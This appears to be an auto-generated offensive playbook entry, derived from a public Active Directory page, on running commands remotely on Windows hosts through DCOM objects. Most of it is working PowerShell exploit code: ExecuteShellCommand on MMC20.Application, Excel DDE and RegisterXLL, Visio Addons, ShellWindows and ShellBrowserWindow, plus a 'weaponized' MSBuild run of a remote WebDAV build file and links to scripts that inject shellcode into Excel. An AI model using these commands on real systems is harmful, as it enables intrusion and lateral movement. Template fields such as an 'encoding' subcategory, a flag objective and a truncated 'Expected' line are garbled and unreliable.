# Internal - DCOM

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-65E386BB17B61CD1`
> Repository: swisskyrepo/InternalAllTheThings
> Original path: docs/active-directory/internal-dcom.md
> Source: https://github.com/swisskyrepo/InternalAllTheThings/blob/203bb0c0b290bf7c9158c32d43523b8d66f292c1/docs/active-directory/internal-dcom.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

This COM object (MMC20.Application) allows you to script components of MMC snap-in operations. there is a method named "ExecuteShellCommand" under Document.ActiveView. n0tty/powershellery/Invoke-MMC20RCE.ps1

## Concept

This COM object (MMC20.Application) allows you to script components of MMC snap-in operations. there is a method named "ExecuteShellCommand" under Document.ActiveView. n0tty/powershellery/Invoke-MMC20RCE.ps1

## Objective

Reproduce the documented solution for Internal - DCOM and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- DCOM via MMC Application Class
- DCOM via Office
- DCOM via ShellExecute
- DCOM via ShellBrowserWindow

## Tools

python, impacket, bloodhound

## Phases

### analysis: DCOM via MMC Application Class

This COM object (MMC20.Application) allows you to script components of MMC snap-in operations. there is a method named "ExecuteShellCommand" under Document.ActiveView. n0tty/powershellery/Invoke-MMC20RCE.ps1

```bash
PS C:\> $com = [activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application","{target_ip}"))
PS C:\> $com.Document.ActiveView.ExecuteShellCommand("C:\Windows\System32\calc.exe",$null,$null,7)
PS C:\> $com.Document.ActiveView.ExecuteShellCommand("C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",$null,"-enc DFDFSFSFSFSFSFSFSDFSFSF  ","7")

# Weaponized example with MSBuild
PS C:\> [System.Activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application","{target_ip}")).Document.ActiveView.ExecuteShellCommand("c:\windows\Microsoft.NET\Framework\v4.0.30319\MSBuild.exe",$null,"\\{target_ip}\webdav\build.xml","7")
```

### analysis: DCOM via Office

Excel.Application DDEInitiate RegisterXLL Outlook.Application CreateObject->Shell.Application->ShellExecute CreateObject->ScriptControl (office-32bit only) Visio.InvisibleApp (same as Visio.Application, but should not show the Visio window) Addons ExecuteLine Word.Application RunAutoMacro

```bash
# Powershell script that injects shellcode into excel.exe via ExecuteExcel4Macro through DCOM
Invoke-Excel4DCOM64.ps1 https://gist.github.com/Philts/85d0f2f0a1cc901d40bbb5b44eb3b4c9
Invoke-ExShellcode.ps1 https://gist.github.com/Philts/f7c85995c5198e845c70cc51cd4e7e2a

# Using Excel DDE
PS C:\> $excel = [activator]::CreateInstance([type]::GetTypeFromProgID("Excel.Application", "$ComputerName"))
PS C:\> $excel.DisplayAlerts = $false
PS C:\> $excel.DDEInitiate("cmd", "/c calc.exe")

# Using Excel RegisterXLL
# Can't be used reliably with a remote target
Require: reg add HKEY_CURRENT_USER\Software\Microsoft\Office\16.0\Excel\Security\Trusted Locations /v AllowsNetworkLocations /t REG_DWORD /d 1
$excel = [activator]::CreateInstance([type]::GetTypeFromProgID("Excel.Application", "$ComputerName"))
$excel.RegisterXLL("EvilXLL.dll")

# Using Visio
$visio = [activator]::CreateInstance([type]::GetTypeFromProgID("Visio.InvisibleApp", "$ComputerName"))
$visio.Addons.Add("C:\Windows\System32\cmd.exe").Run("/c calc")
```

**Expected:** show the Visio window) Addons ExecuteLine Word.

### exploitation: DCOM via ShellExecute

Perform the documented DCOM via ShellExecute step.

```bash
$com = [Type]::GetTypeFromCLSID('9BA05972-F6A8-11CF-A442-00A0C90A8F39',"{target_ip}")
$obj = [System.Activator]::CreateInstance($com)
$item = $obj.Item()
$item.Document.Application.ShellExecute("cmd.exe","/c calc.exe","C:\windows\system32",$null,0)
```

### exploitation: DCOM via ShellBrowserWindow

:warning: Windows 10 only, the object doesn't exists in Windows 7

```bash
$com = [Type]::GetTypeFromCLSID('C08AFD90-F2A1-11D1-8455-00A0C91F3880',"{target_ip}")
$obj = [System.Activator]::CreateInstance($com)
$obj.Application.ShellExecute("cmd.exe","/c calc.exe","C:\windows\system32",$null,0)
```

## Source

- Repository: `swisskyrepo/InternalAllTheThings`
- Path: `docs/active-directory/internal-dcom.md`
- Commit: `203bb0c0b290bf7c9158c32d43523b8d66f292c1`
- URL: https://github.com/swisskyrepo/InternalAllTheThings/blob/203bb0c0b290bf7c9158c32d43523b8d66f292c1/docs/active-directory/internal-dcom.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
